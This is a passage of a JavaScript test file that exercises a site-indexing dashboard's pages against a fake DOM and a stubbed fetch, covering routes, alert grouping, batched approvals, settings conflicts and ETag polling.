"use strict";
// The work pages in app.js (and ops.js), run against a small stand-in for the browser: the route table, every old and
// new hash, the badges, grouped alerts, bulk approvals in slices, settings that post only what changed, the request
// list against the prune queue, the cheap poll, and the numbers every page shares. The data is the 30 Nov fixture from
// tests/today.test.cjs.
const test = require("node:test"), assert = require("node:assert/strict");
const fs = require("node:fs"), vm = require("node:vm"), path = require("node:path");
const { fixtures } = require("./today.test.cjs");
require("../public/guide.js");
const G = globalThis.IndexGuide;
const pub = (f) => fs.readFileSync(path.join(__dirname, "../public", f), "utf8");

/* ------------------------------------------------------------------ a small DOM */
class FakeNode {
  constructor() { this.childNodes = []; this.parentNode = null; }
  get textContent() { return this.childNodes.map((c) => c.textContent).join(""); }
  set textContent(v) { for (const c of this.childNodes) c.parentNode = null; this.childNodes = []; if (v !== "" && v !== null && v !== undefined) this.appendChild(new FakeText(String(v))); }
  get innerText() { return this.textContent; }
  get firstChild() { return this.childNodes[0] || null; }
  appendChild(n) {
    if (n.parentNode) n.parentNode.removeChild(n);
    n.parentNode = this;
    this.childNodes.push(n);
    return n;
  }
  removeChild(n) { const i = this.childNodes.indexOf(n); if (i >= 0) this.childNodes.splice(i, 1); n.parentNode = null; return n; }
  insertBefore(n, ref) {
    if (n.parentNode) n.parentNode.removeChild(n);
    const i = ref ? this.childNodes.indexOf(ref) : -1;
    n.parentNode = this;
    if (i < 0) this.childNodes.push(n); else this.childNodes.splice(i, 0, n);
    return n;
  }
  append(...nodes) { for (const n of nodes) this.appendChild(n instanceof FakeNode ? n : new FakeText(String(n))); }
  replaceChildren(...nodes) { this.textContent = ""; this.append(...nodes); }          // like the DOM: a null becomes the text "null"
  replaceWith(n) { const p = this.parentNode; if (p) { p.insertBefore(n, this); p.removeChild(this); } }
  remove() { if (this.parentNode) this.parentNode.removeChild(this); }
}
class FakeText extends FakeNode {
  constructor(t) { super(); this.data = t; this.nodeType = 3; }
  get textContent() { return this.data; }
  set textContent(v) { this.data = String(v); }
}
const PROPS = { value: "value", checked: "checked", disabled: "disabled", selected: "selected", open: "open", hidden: "hidden", id: "id" };
class FakeElement extends FakeNode {
  constructor(tag) {
    super();
    this.tagName = tag.toUpperCase(); this.nodeType = 1; this.attrs = new Map(); this.style = {}; this.listeners = {};
    this.className = ""; this.value = ""; this.checked = false; this.disabled = false; this.selected = false; this.open = false; this.hidden = false; this.id = "";
  }
  setAttribute(k, v) {
    v = String(v);
    if (k === "class") { this.className = v; return; }
    this.attrs.set(k, v);
    if (PROPS[k]) this[PROPS[k]] = ["value", "id"].includes(k) ? v : true;
  }
  getAttribute(k) { if (k === "class") return this.className; if (k === "id") return this.id || null; return this.attrs.has(k) ? this.attrs.get(k) : null; }
  hasAttribute(k) { return this.getAttribute(k) !== null; }
  removeAttribute(k) { this.attrs.delete(k); if (PROPS[k] && k !== "value" && k !== "id") this[PROPS[k]] = false; }
  addEventListener(type, fn) { (this.listeners[type] ||= []).push(fn); }
  removeEventListener(type, fn) { this.listeners[type] = (this.listeners[type] || []).filter((f) => f !== fn); }
  dispatch(type, extra = {}) {
    const ev = { type, target: this, currentTarget: this, preventDefault() {}, stopPropagation() {}, ...extra };
    return Promise.all((this.listeners[type] || []).map((fn) => fn(ev)));
  }
  click() { return this.dispatch("click"); }
  get children() { return this.childNodes.filter((c) => c.nodeType === 1); }
  get dataset() { return Object.fromEntries([...this.attrs].filter(([k]) => k.startsWith("data-")).map(([k, v]) => [k.slice(5).replace(/-(\w)/g, (_, c) => c.toUpperCase()), v])); }
  get classList() {
    const el = this, list = () => el.className.split(/\s+/).filter(Boolean);
    return { add: (...c) => { el.className = [...new Set([...list(), ...c])].join(" "); }, remove: (...c) => { el.className = list().filter((x) => !c.includes(x)).join(" "); },
      contains: (c) => list().includes(c),
      toggle: (c, force) => {                     // like the DOM: with force, true adds and false removes
        const on = force === undefined ? !list().includes(c) : Boolean(force);
        el.className = on ? [...new Set([...list(), c])].join(" ") : list().filter((x) => x !== c).join(" ");
        return on;
      } };
  }
  all() { return this.children.flatMap((c) => [c, ...c.all()]); }
  querySelectorAll(sel) { return this.all().filter((el) => matches(el, sel)); }
  querySelector(sel) { return this.querySelectorAll(sel)[0] || null; }
  closest(sel) { let el = this; while (el && el.nodeType === 1) { if (matches(el, sel)) return el; el = el.parentNode; } return null; }
  focus() {} blur() {} scrollIntoView() {} showModal() { this.open = true; } close() { this.open = false; }
  getBoundingClientRect() { return { top: 0, left: 0, right: 0, bottom: 0, width: 0, height: 0 }; }
}
// Compound selectors (tag, #id, .class, [attr], [attr="v"]), descendant combinators and comma lists.
function matchOne(el, part) {
  const m = part.match(/^([a-zA-Z0-9*-]+)?((?:[#.][\w-]+|\[[^\]]+\])*)$/);
  if (!m) throw new Error(`selector not supported: ${part}`);
  if (m[1] && m[1] !== "*" && el.tagName !== m[1].toUpperCase()) return false;
  for (const bit of m[2].match(/[#.][\w-]+|\[[^\]]+\]/g) || []) {
    if (bit[0] === "#" && el.id !== bit.slice(1)) return false;
    if (bit[0] === "." && !el.classList.contains(bit.slice(1))) return false;
    if (bit[0] === "[") {
      const [, k, v] = bit.match(/^\[([\w-]+)(?:="?([^"\]]*)"?)?\]$/);
      const have = k === "open" ? (el.open ? "" : null) : el.getAttribute(k);
      if (have === null || (v !== undefined && have !== v)) return false;
    }
  }
  return true;
}
function matches(el, sel) {
  return sel.split(",").some((s) => {
    const parts = s.trim().split(/\s+/);
    if (!matchOne(el, parts[parts.length - 1])) return false;
    let i = parts.length - 2, up = el.parentNode;
    while (i >= 0 && up && up.nodeType === 1) { if (matchOne(up, parts[i])) i--; up = up.parentNode; }
    return i < 0;
  });
}
const document = new FakeElement("#document");
Object.assign(document, {
  hidden: false, activeElement: null, title: "",
  createElement: (t) => new FakeElement(t), createElementNS: (_, t) => new FakeElement(t), createTextNode: (t) => new FakeText(String(t)),
  getElementById: (id) => document.all().find((e) => e.id === id) || null,
});
const html = new FakeElement("html"), head = new FakeElement("head"), body = new FakeElement("body");
document.append(html); html.append(head, body);
document.head = head; document.body = body;
const el = (tag, id, kids = []) => { const e = new FakeElement(tag); if (id) e.id = id; e.append(...kids); return e; };
body.append(el("h1", "page-title"), el("a", "status-chip"), el("div", "side-status"),
  ...["b-today", "b-approvals", "b-alerts", "b-links", "b-prune", "b-crawl"].map((id) => el("span", id)),
  el("button", "logout"), el("button", "theme-btn"),
  el("dialog", "run-dlg", [el("form", "run-form", [el("select", "run-site"), el("input", "run-nosubmit"), el("input", "run-force"), el("input", "run-dry"), el("button", "run-cancel")])]),
  el("main", null, [el("div", "app")]));

/* ------------------------------------------------------------------ the browser around it */
const NOW = Date.now();
const iso = (ms) => new Date(ms).toISOString();
const COLS = ["url", "bucket", "flags", "reason", "action", "value", "title", "in_sitemap", "checked_at", "inspected_at", "google_verdict", "gsc_clicks", "bing_clicks"];
function siteTable(site, at) {
  const row = (slug, bucket, extra = {}) => COLS.map((k) => ({ url: `https://${site}/${slug}/`, bucket, flags: "", reason: "", action: "", value: 1, title: slug,
    in_sitemap: 1, checked_at: iso(NOW - 3600e3), inspected_at: iso(NOW - 7200e3), google_verdict: "NEUTRAL", gsc_clicks: 0, bing_clicks: 0, ...extra })[k]);
  return { site, generated_at: at || iso(NOW - 3600e3), cols: COLS,
    rows: [row("ok", "INDEXED"), row("gone", "BROKEN", { gsc_clicks: 5 }), row("down", "SERVER_ERROR"), row("hidden", "NOINDEX"), row("copy", "CRAWLED_NOT_INDEXED", { flags: "NEAR_DUPLICATE" }),
      row("other", "GOOGLE_PICKED_OTHER"), row("new", "UNKNOWN_TO_GOOGLE")],
    prune: [{ url: `https://${site}/hidden/`, title: "Hidden", decision: "noindex", why: "Earns nothing.", google_clicks_90d: 0, google_impr_90d: 2, bing_clicks: 0, bing_impr: 0, words: 300 },
      { url: `https://${site}/ok/`, title: "OK", decision: "keep", why: "Earns clicks.", google_clicks_90d: 9, google_impr_90d: 200, bing_clicks: 1, bing_impr: 30, words: 900 }],
    crawl: { googlebot_7d: 40, bingbot_7d: 12, status_7d: { 200: 36, 404: 4 }, series: [["2026-11-29", 20, 0, 6], ["2026-11-30", 20, 0, 6]], errors_7d: [] } };
}
const json = (status, body, headers = {}) => ({ status, ok: status >= 200 && status < 300,
  headers: { get: (k) => ({ "content-type": body === undefined ? "" : "application/json", ...Object.fromEntries(Object.entries(headers).map(([a, b]) => [a.toLowerCase(), b])) })[k.toLowerCase()] || null },
  json: async () => body, text: async () => JSON.stringify(body) });
const NET = { calls: [], summary: null, state: null, status: null, stateEtag: '"s2-1-1"', summaryEtag: '"sum-1"', override: {} };
globalThis.fetch = async (url, opts = {}) => {
  const method = opts.method || "GET";
  const body = opts.body ? JSON.parse(opts.body) : undefined;
  const inm = (opts.headers || {})["If-None-Match"] || null;
  // The version pin (?at=<table_at>) is recorded on its own, so the URLs below read as the page and part asked for.
  const u = new URL(String(url), "https://dash.test");
  const at = u.searchParams.get("at");
  u.searchParams.delete("at");
  NET.calls.push({ url: u.pathname + u.search, method, body, inm, at });
  const path_ = String(url).split("?")[0];
  if (NET.override[`${method} ${path_}`]) return NET.override[`${method} ${path_}`](body, url);
  if (method === "POST") {
    if (path_ === "/api/url") return json(200, { ok: true, url_state: { url: body.url, site: body.site, ...(body.action === "requested" ? { requested_at: iso(Date.now()) } : {}) } });
    return json(200, { ok: true, changed: (body && body.ids ? body.ids.length : 1) });
  }
  if (path_ === "/api/state") return inm === NET.stateEtag ? json(304) : json(200, NET.state, { ETag: NET.stateEtag });
  if (path_ === "/api/data/summary") return inm === NET.summaryEtag ? json(304) : json(200, NET.summary, { ETag: NET.summaryEtag });
  if (path_ === "/api/status") return json(200, NET.status);
  if (path_ === "/api/data/health") return json(204);
  if (path_ === "/api/uptime") return json(200, { days: 14, buckets: Array.from({ length: 14 * 24 }, (_, i) => ({ start: `${iso(NOW - (14 * 24 - i) * 3600e3).slice(0, 13)}:00:00Z`, ticks: i % 5 ? 6 : 0, busy: 0 })) });
  const m = path_.match(/^\/api\/data\/site\/([^/]+)$/);
  if (m) { const site = decodeURIComponent(m[1]); return String(url).includes("part=") ? json(404, { error: "not found" }) : json(200, siteTable(site), { ETag: `"t-${site}"` }); }
  return json(404, { error: "not found" });
};
const realTimeout = setTimeout;
globalThis.setTimeout = (fn, ms, ...a) => { const t = realTimeout(fn, ms, ...a); if (t && t.unref) t.unref(); return t; };
globalThis.setInterval = () => 0;                 // the 60-s poll is driven by hand here
globalThis.document = document;
globalThis.window = globalThis;
globalThis.addEventListener = () => {};
globalThis.scrollTo = () => {};
globalThis.location = { hash: "", pathname: "/", replace(u) { this.replaced = u; } };
globalThis.Node = FakeNode;
globalThis.DOMParser = class { parseFromString(s) { return { body: { textContent: s.replace(/^<!doctype html><body>/, "").replace(/<[^>]*>/g, "").replace(/&#(\d+);/g, (_, n) => String.fromCharCode(n)).replace(/&amp;/g, "&") } }; } };
globalThis.confirm = () => true;
globalThis.URL.createObjectURL = () => "blob:x";

const settle = async (n = 6) => { for (let i = 0; i < n; i++) await new Promise((r) => setImmediate(r)); };
function freshData(edit) {
  const { summary, state } = fixtures.nov30();
  summary.generated_at = iso(NOW - 3600e3);
  state.settings.engine_last_seen = { value: { at: iso(NOW - 4 * 60e3), version: "x" }, updated_at: iso(NOW - 4 * 60e3) };
  state.links ||= []; state.cleanups ||= []; state.prunes ||= []; state.fixes ||= []; state.alerts ||= [];
  if (edit) edit(summary, state);
  NET.summary = summary; NET.state = state;
  NET.status = { engine_last_seen: state.settings.engine_last_seen.value, engine_health: null, state_etag: NET.stateEtag,
    counts: { alerts_high: 0, alerts_warn: 0, prunes_proposed: state.prunes.filter((p) => p.status === "proposed").length,
      cleanups_proposed: state.cleanups.filter((c) => c.status === "proposed").length, links_proposed: state.links.filter((l) => l.status === "proposed").length,
      strict_waiting: 0, undo_failed: 0, fixes_open: state.fixes.filter((f) => f.status === "open").length } };
  return { summary, state };
}
freshData();

/* ------------------------------------------------------------------ load the scripts in page order */
vm.runInThisContext(pub("workspace-model.js"), { filename: "workspace-model.js" });
vm.runInThisContext(pub("ops.js"), { filename: "ops.js" });
vm.runInThisContext(pub("app.js"), { filename: "app.js" });
vm.runInThisContext(pub("today.js"), { filename: "today.js" });
vm.runInThisContext(pub("actions-model.js"), { filename: "actions-model.js" });
vm.runInThisContext(pub("actions.js"), { filename: "actions.js" });
const A = vm.runInThisContext(`({ S, ROUTES, ALERT_ACTION, QUEUES, chunks, plural, signature, loadAll, loadSite, openRequests, queueAct, poll,
  get render() { return render; } })`);
const S = A.S;
const app = () => document.getElementById("app");
const text = () => app().textContent;
async function reload(edit) {
  freshData(edit);
  A.S.st = null; A.S.summary = null; A.S.view = {}; A.S.sites = {}; A.S.siteMeta = {};
  await A.loadAll();
}
async function go(hash) {
  location.hash = hash;
  await globalThis.render();
  await settle();
  return text();
}
const posts = (p) => NET.calls.filter((c) => c.method === "POST" && c.url === p);
const button = (label, root = app()) => root.querySelectorAll("button").find((b) => b.textContent.trim().startsWith(label));

const OLD = ["", "recovery", "prune", "links", "requests", "fixes", "alerts", "runs", "overview", "results", "growth", "revival", "crawl", "plan", "connections", "settings", "site"];
const NEW = ["approvals", "cleanups", "sites", "activity", "pages"];

test("the route table: Today at '', the new hubs, and every old route kept as an alias", async () => {
  await settle();
  for (const r of [...OLD, ...NEW]) assert.ok(Object.hasOwn(A.ROUTES, r), `#/${r} is routed`);
  const src = pub("app.js");
  assert.ok(!/function viewActionCenter|function priorities\(/.test(src), "the old Action Center and the local priorities() are gone");
  assert.match(A.ROUTES[""].view.toString(), /viewToday\(\)/);
  assert.equal(await go("#/overview").then(() => app().querySelector("h1").textContent), "Analytics");
});

test("every old and new hash renders without an error, with its heading set", async () => {
  await reload();
  const hashes = ["#/", "#/approvals", "#/approvals?tab=cleanups", "#/approvals?tab=links", "#/approvals?tab=requests", "#/approvals?tab=fixes", "#/cleanups",
    "#/sites", "#/activity", "#/activity?tab=alerts", "#/activity?tab=results", "#/activity?tab=overview", "#/pages", "#/pages?site=", "#/recovery",
    "#/recovery?site=gearuptofit.com", "#/recovery/gearuptofit.com", "#/prune", "#/prune?site=mysticaldigits.com", "#/links", "#/requests", "#/fixes",
    "#/alerts", "#/alerts?site=mysticaldigits.com", "#/runs", "#/overview", "#/results", "#/growth", "#/revival", "#/crawl", "#/crawl?site=tenderatlas.shop",
    "#/plan", "#/connections", "#/settings", "#/site/tenderatlas.shop", "#/site/", "#/no-such-page"];
  for (const hash of hashes) {
    const t = await go(hash);
    assert.ok(!/Could not load this page/.test(t), `${hash}: ${t.slice(0, 300)}`);
    assert.ok(!/null|undefined|NaN|\[object /.test(t), `${hash} shows no empty value: ${t.match(/.{0,60}(null|undefined|NaN|\[object ).{0,20}/)}`);
    assert.ok(app().children.length, `${hash} drew something`);
    assert.ok(document.getElementById("page-title").textContent, `${hash} has a heading`);
  }
  assert.match(await go("#/site/tenderatlas.shop"), /Data from 1 h ago/, "a site page says how old its table is");
  assert.match(await go("#/recovery/gearuptofit.com"), /gearuptofit\.com: page decisions[\s\S]*Earns nothing\./);
  assert.match(await go("#/crawl?site=tenderatlas.shop"), /Googlebot fetches in 7 days/);
  assert.match(await go("#/approvals"), /Prune 590/);
  assert.match(await go("#/no-such-page"), /Search has nearly stopped showing 3 sites/, "anything unknown is Today");
});

test("a slow page that finishes after the owner moved on never paints over the page asked for since", async () => {
  await reload();
  let release;
  NET.override["GET /api/data/site/tenderatlas.shop"] = () => new Promise((r) => { release = () => r(json(200, siteTable("tenderatlas.shop"))); });
  location.hash = "#/site/tenderatlas.shop";
  const slow = globalThis.render();
  await settle();
  assert.match(text(), /Loading tenderatlas\.shop/, "a skeleton at once");
  await go("#/alerts");
  release();
  await slow; await settle();
  assert.equal(document.getElementById("page-title").textContent, "Alerts");
  assert.ok(app().querySelector("h1").textContent === "Alerts");
  delete NET.override["GET /api/data/site/tenderatlas.shop"];
});

test("the badges: Approvals and Today from IndexGuide, links from /api/status, prunes waiting on live sites", async () => {
  await reload();
  await A.poll();
  const b = G.badges(S.summary, S.st, Date.now());
  const num = (id) => Number(document.getElementById(id).textContent || 0);
  assert.equal(num("b-approvals"), Math.min(b.approvals, 999));
  assert.equal(num("b-today"), b.today);
  assert.equal(num("b-prune"), S.st.prunes.filter((p) => p.status === "proposed" && !(S.st.settings.sites_disabled || {}).value?.includes(p.site)).length);
  assert.equal(num("b-links"), NET.status.counts.links_proposed);
  assert.ok(document.getElementById("status-chip").className.startsWith("status-chip s-"));
});

test("crawler access distinguishes observed probes, robots rules, unknown and stale evidence", () => {
  const card = vm.runInThisContext("aiAccessCard");
  const evidence = { checked_at: new Date().toISOString(), bots: [
    { bot: "Googlebot", state: "robots_only", http: null },
    { bot: "OAI-SearchBot", state: "allowed", http: 200 },
    { bot: "ChatGPT-User", state: "blocked_edge", http: 403 },
    { bot: "bingbot", state: "allowed", http: null }
  ] };
  const fresh = card([{ site: "example.test", ai_access: evidence }]).textContent;
  assert.match(fresh, /HTTP 200/);
  assert.match(fresh, /Robots only/);
  assert.match(fresh, /Edge suspect/);
  assert.match(fresh, /Unknown/);
  assert.match(fresh, /not proof of access/);
  assert.doesNotMatch(fresh, /Every search and AI search crawler can read/);
  const old = card([{ site: "example.test", ai_access: { ...evidence, checked_at: "2000-01-01T00:00:00Z" } }]).textContent;
  assert.match(old, /Stale/);
  assert.doesNotMatch(old, /Restrictions or suspected edge blocks:/);
});

test("every alert kind in the data and the new ones has one next step", () => {
  const kinds = ["became_blocked", "pages_blocked", "unblocked", "pages_unblocked", "dropped_from_google", "newly_indexed", "content_shrank", "site_unavailable",
    "site_failing", "fetch_errors", "googlebot_errors", "googlebot_missing", "sitemap_shrank", "sitemap_unstable", "sitemap_grew", "sitemap_pruned",
    "traffic_drop_google", "traffic_drop_bing", "traffic_up_google", "traffic_up_bing", "bing_index_bloat", "bing_robots_blocked", "bing_server_errors",
    "bing_missing_pages", "revival_duplicate_urls", "ai_search_blocked", "ai_search_unblocked", "ai_training_access", "autonomous_paused", "engine_updated",
    "engine_rolled_back", "engine_update_blocked", "engine_update_rejected",
    // new with this release
    "inspection_errors", "fresh_site_unreachable", "engine_run_killed", "engine_task_reverted", "access_wordpress", "access_google", "access_bing",
    "upload_incomplete", "database_damaged", "autonomous_blocked_no_login", "pages_dropped", "pages_redirected", "engine_offline",
    "equity_at_risk", "content_churn", "rankings_collapsed"];
  for (const k of kinds) {
    const a = A.ALERT_ACTION[k];
    assert.ok(a && a.label && typeof a.href === "function", `${k} has an action`);
    assert.match(a.href("a.com", "https://a.com/x/"), /^#\//, `${k} links inside the dashboard`);
  }
});

test("1 warning, 3 urgent and 50 good alerts: the badge, Today and the Alerts header all say 4", async () => {
  const at = iso(NOW - 3600e3);
  await reload((summary, state) => {
    state.alerts = [
      { id: 11, site: "mysticaldigits.com", kind: "became_blocked", severity: "high", acked: 0, at, message: "Now noindex.", url: "https://mysticaldigits.com/a/" },
      { id: 12, site: "mysticaldigits.com", kind: "became_blocked", severity: "high", acked: 0, at, message: "Now noindex.", url: "https://mysticaldigits.com/b/" },
      { id: 13, site: "frenchyfab.com", kind: "became_blocked", severity: "high", acked: 0, at, message: "Now noindex.", url: "https://frenchyfab.com/c/" },
      { id: 14, site: "gearuptogrow.com", kind: "content_shrank", severity: "warn", acked: 0, at, message: "Text shrank.", url: "https://gearuptogrow.com/d/" },
      ...Array.from({ length: 50 }, (_, i) => ({ id: 100 + i, site: "frenchyfab.com", kind: "newly_indexed", severity: "good", acked: 0, at, message: "Indexed." })),
      { id: 99, site: "frenchyfab.com", kind: "content_shrank", severity: "warn", acked: 0, at, message: "Old.", resolved_at: at, resolved_reason: "text is back" },
    ];
  });
  await A.poll();
  assert.equal(document.getElementById("b-alerts").textContent, "4");
  const cards = G.needsYou(S.summary, S.st, null, Date.now());
  assert.equal(cards.filter((c) => c.kind === "alert").reduce((n, c) => n + c.count, 0), 4, "Today's alert cards add up to 4");
  await go("#/alerts");
  assert.equal(app().querySelector("[data-count]").getAttribute("data-count"), "4");
  assert.match(text(), /Good news this week \(50\)/);
  assert.match(text(), /Cleared on its own \(1\)/);
  assert.match(text(), /3 pages became blocked on 2 sites/);

  // Acknowledging the group posts every id in it.
  const before = posts("/api/alert").length;
  const ack = app().querySelectorAll("button[data-ack]").find((b) => b.textContent.startsWith("Acknowledge group"));
  await ack.click(); await settle();
  const sent = posts("/api/alert").slice(before).flatMap((c) => c.body.ids);
  assert.deepEqual(sent.sort(), [11, 12, 13]);

  // ?site= shows that site only.
  await go("#/alerts?site=gearuptogrow.com");
  assert.ok(!/mysticaldigits\.com|frenchyfab\.com/.test(app().querySelectorAll("article").map((a) => a.textContent).join(" ")));
  assert.match(text(), /Text shrank/);
});

test("bulk actions go in slices: 450 links are 5 posts of at most 100", async () => {
  assert.deepEqual(A.chunks(Array.from({ length: 450 }, (_, i) => i), 100).map((c) => c.length), [100, 100, 100, 100, 50]);
  await reload((summary, state) => {
    state.links = Array.from({ length: 450 }, (_, i) => ({ id: i + 1, site: "frenchyfab.com", status: "proposed", source: "https://frenchyfab.com/s/", target: `https://frenchyfab.com/t${i}/`, anchor: "x", context: "x" }));
  });
  const before = posts("/api/link").length;
  await A.queueAct("link", S.st.links.map((l) => l.id), "approve");
  const sent = posts("/api/link").slice(before);
  assert.equal(sent.length, 5);
  assert.ok(sent.every((c) => c.body.ids.length <= 100 && c.body.action === "approve"));
  assert.equal(new Set(sent.flatMap((c) => c.body.ids)).size, 450);
});

test("'Undo all 24 h' on one site undoes only that site's recent changes", async () => {
  const recent = iso(NOW - 2 * 3600e3), old = iso(NOW - 3 * 86400e3);
  await reload((summary, state) => {
    state.prunes = [
      { id: "a1", site: "frenchyfab.com", status: "applied", applied_at: recent, url: "https://frenchyfab.com/1/", action: "noindex", why: "Earns nothing." },
      { id: "a2", site: "frenchyfab.com", status: "applied", applied_at: recent, url: "https://frenchyfab.com/2/", action: "noindex", why: "Earns nothing." },
      { id: "a3", site: "frenchyfab.com", status: "applied", applied_at: old, url: "https://frenchyfab.com/3/", action: "noindex", why: "Earns nothing." },
      { id: "b1", site: "mysticaldigits.com", status: "applied", applied_at: recent, url: "https://mysticaldigits.com/1/", action: "noindex", why: "Earns nothing." },
    ];
  });
  await go("#/prune?site=frenchyfab.com");
  await button("Applied").click(); await settle();
  const before = posts("/api/prune").length;
  await button("Undo all 24 h").click(); await settle();
  const sent = posts("/api/prune").slice(before);
  assert.deepEqual(sent.map((c) => [c.body.action, [...c.body.ids].sort()]), [["undo", ["a1", "a2"]]]);
});

test("queue cards: the reason is visible text, and an undo that failed offers only 'Retry undo'", async () => {
  await reload((summary, state) => {
    state.prunes = [{ id: "p1", site: "frenchyfab.com", status: "proposed", url: "https://frenchyfab.com/1/", action: "noindex", why: "0 clicks and 3 impressions in 90 days.", evidence: { google_impr_90d: 3, age_days: 400 } },
      { id: "p2", site: "frenchyfab.com", status: "undo_failed", url: "https://frenchyfab.com/2/", action: "noindex", why: "x", result: "The rule is still served." }];
    state.cleanups = [{ id: "c1", site: "mysticaldigits.com", status: "proposed", url: "https://mysticaldigits.com/x/", title: "X", words: 1127, owner_only: true,
      sections: [{ heading: "Sources and further reading", kind: "boilerplate", words: 600 }, ...Array.from({ length: 6 }, (_, i) => ({ heading: `Note ${i}`, kind: "numbered", words: 88 }))] }];
    state.links = [{ id: 7, site: "gearuptofit.com", status: "proposed", source: "https://gearuptofit.com/s/", target: "https://gearuptofit.com/t/", anchor: "run", context: "run fast", why: "Its best page." }];
  });
  await go("#/prune");
  assert.match(text(), /0 clicks and 3 impressions in 90 days\./);
  await button("Needs a look").click(); await settle();
  const card = app().querySelector('article[data-id="p2"]');
  assert.match(card.textContent, /Undo failed: still live/);
  assert.deepEqual(card.querySelectorAll("button").map((b) => b.textContent), ["Retry undo"]);
  await go("#/cleanups");
  assert.match(text(), /7 sections, 1,127 words to cut/);
  assert.match(text(), /only you/);
  assert.match(text(), /“Sources and further reading”/);
  assert.ok(!/Note 3/.test(text()), "the preview is closed until asked for");
  await button("Preview").click();
  assert.match(text(), /Note 3/);
  await go("#/links");
  assert.match(text(), /needs your click/);
  assert.match(text(), /Why: Its best page\./);
});

test("'Approve all' never includes gearuptofit, whose own rules ask for a click on every change", async () => {
  await reload((summary, state) => {
    state.cleanups = [
      { id: "g1", site: "gearuptofit.com", status: "proposed", url: "https://gearuptofit.com/a/", title: "A", words: 100, sections: [{ heading: "Notes #1", kind: "numbered", words: 100 }] },
      { id: "m1", site: "mysticaldigits.com", status: "proposed", url: "https://mysticaldigits.com/a/", title: "B", words: 100, sections: [{ heading: "Notes #1", kind: "numbered", words: 100 }] }];
  });
  await go("#/cleanups");
  assert.match(text(), /gearuptofit\.com: its own rules ask for your click on every change/);
  const before = posts("/api/cleanup").length;
  await button("Approve all 1").click(); await settle();
  assert.deepEqual(posts("/api/cleanup").slice(before).map((c) => c.body), [{ ids: ["m1"], action: "approve" }]);
  await go("#/cleanups?site=gearuptofit.com");
  assert.equal(button("Approve all"), undefined, "one at a time on that site");
  assert.ok(app().querySelector('article[data-id="g1"]').querySelectorAll("button").some((b) => b.textContent === "Approve"));
});

test("Settings posts only the keys that changed, with their versions; a 409 reloads", async () => {
  await reload((summary, state) => { state.settings.links_per_site_per_day = { value: 5, updated_at: "2026-11-29T10:00:00Z" }; });
  await go("#/settings");
  const input = app().querySelector('input[name="links_per_site_per_day"]');
  input.value = "3";
  const before = posts("/api/settings").length;
  await button("Save settings").click(); await settle();
  const sent = posts("/api/settings").slice(before);
  assert.deepEqual(sent.map((c) => c.body), [{ links_per_site_per_day: 3, _expected: { links_per_site_per_day: "2026-11-29T10:00:00Z" } }]);

  // Another device saved first: nothing is overwritten, the page reloads and says so.
  await go("#/settings");
  NET.override["POST /api/settings"] = () => json(409, { error: "changed elsewhere", current: {} });
  const stateLoads = NET.calls.filter((c) => c.url === "/api/state").length;
  app().querySelector('input[name="submit_paused"]').checked = true;
  await button("Save settings").click(); await settle();
  delete NET.override["POST /api/settings"];
  assert.ok(NET.calls.filter((c) => c.url === "/api/state").length > stateLoads, "state asked for again");
  assert.match(document.body.querySelector(".toast").textContent, /Changed on another device; reloaded/);
  assert.match(text(), /Undo requests still run/);
  assert.match(text(), /Run without a console window/);
});

test("the request list never offers a page the prune queue takes out, on Requests or the Plan", async () => {
  await reload((summary, state) => {
    summary.actions = summary.requests.map((r) => ({ ...r, action: "request", p_now: 0.1, p_after: 0.3 }));
    state.prunes = [{ id: "x", site: "frenchyfab.com", url: "https://frenchyfab.com/b/", status: "proposed", action: "noindex" }];
  });
  assert.ok(!A.openRequests().some((r) => r.url === "https://frenchyfab.com/b/"));
  await go("#/requests");
  assert.equal(app().querySelector('[data-url="https://frenchyfab.com/b/"]'), null);
  assert.match(text(), /of about 10 today/);
  await go("#/plan");
  assert.equal(app().querySelector('[data-url="https://frenchyfab.com/b/"]'), null);
  assert.ok(app().querySelector('[data-url="https://signalroom.store/c/"]'));
});

test("the Search Console button marks the page requested at once and moves it to Done", async () => {
  await reload();
  await go("#/requests");
  const link = app().querySelector('a[data-request="https://signalroom.store/c/"]');
  assert.ok(link, "the request card has its Search Console link");
  const before = posts("/api/url").length;
  await link.click(); await settle(10);
  await new Promise((r) => realTimeout(r, 60)); await settle();
  const sent = posts("/api/url").slice(before);
  assert.deepEqual(sent.map((c) => [c.body.url, c.body.action]), [["https://signalroom.store/c/", "requested"]]);
  await go("#/requests");
  assert.match(text(), /Done in the last 14 days \(1\)/);
  assert.match(document.body.querySelector(".toast").textContent, /Marked as requested/);
});

test("a heartbeat alone redraws nothing; an unchanged poll asks only for /api/status (and 304s)", async () => {
  await reload();
  await go("#/alerts");
  const drawn = app().firstChild;
  let renders = 0;
  const real = globalThis.render;
  globalThis.render = async () => { renders++; };
  try {
    NET.status = { ...NET.status, engine_last_seen: { at: iso(Date.now()), version: "x" } };
    const n = NET.calls.length;
    await A.poll();
    const asked = NET.calls.slice(n);
    assert.equal(renders, 0, "no redraw");
    assert.equal(app().firstChild, drawn, "the page (and anything opened on it) stays");
    assert.ok(asked.every((c) => c.url === "/api/status" || c.inm), `only status or conditional asks: ${JSON.stringify(asked.map((c) => c.url))}`);
    assert.ok(!asked.some((c) => c.url === "/api/state"), "state's version did not move");
    // A real change: the version moves, state is asked for with If-None-Match, and the page redraws.
    NET.stateEtag = '"s2-1-2"';
    NET.state.alerts.push({ id: 77, site: "frenchyfab.com", kind: "content_shrank", severity: "warn", acked: 0, at: iso(Date.now()), message: "Shrank." });
    NET.status = { ...NET.status, state_etag: `W/${NET.stateEtag}` };
    await A.poll();
    assert.equal(renders, 1);
    assert.ok(NET.calls.some((c) => c.url === "/api/state" && c.inm === '"s2-1-1"'));
  } finally { globalThis.render = real; }
});

test("loading fails: a banner with the true age and Retry; the next good poll removes it", async () => {
  await reload();
  NET.override["GET /api/status"] = () => { throw new TypeError("Failed to fetch"); };
  await A.poll();
  const banner = document.body.querySelector(".banner.stale");
  assert.ok(banner, "a stale banner");
  assert.match(banner.textContent, /Can't reach the dashboard; showing data from just now/);
  assert.ok(button("Retry", banner));
  delete NET.override["GET /api/status"];
  await A.poll();
  assert.equal(document.body.querySelector(".banner.stale"), null);
});

test("a site table is fetched again only when the summary says it changed", async () => {
  await reload((summary) => { summary.sites.find((s) => s.site === "frenchyfab.com").table_at = "2026-11-30T09:00:00Z"; });
  await settle();
  const start = NET.calls.length;
  const count = () => NET.calls.slice(start).filter((c) => c.url === "/api/data/site/frenchyfab.com").length;
  await A.loadSite("frenchyfab.com");
  await A.loadSite("frenchyfab.com");
  assert.equal(count(), 1, "cached while table_at holds");
